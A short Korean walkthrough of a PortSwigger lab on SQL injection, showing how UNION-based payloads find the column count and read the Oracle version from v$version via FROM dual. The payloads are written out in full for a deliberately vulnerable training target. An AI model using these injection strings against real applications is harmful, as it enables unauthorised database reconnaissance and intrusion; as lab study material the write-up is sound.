# UNION 공격으로 Oracle 버전 조회

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle)
- 주제: SQL injection · 난이도: 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

Oracle DB의 버전 문자열을 화면에 띄운다.

## 풀이

1. 컬럼 수 확인 — Oracle은 `FROM dual` 이 필요하다.

   ```
   ' ORDER BY 1--      (정상)
   ' ORDER BY 2--      (정상)
   ' ORDER BY 3--      (에러 → 컬럼 2개)
   ' UNION SELECT NULL,NULL FROM dual--   (정상 확인)
   ```

2. 버전 조회 — Oracle 버전은 `v$version` 뷰에 있다.

   ```
   ' UNION SELECT BANNER, NULL FROM v$version--
   ```

## 포인트

- Oracle은 `FROM` 없는 SELECT가 안 되므로 항상 `FROM dual` 을 붙인다.
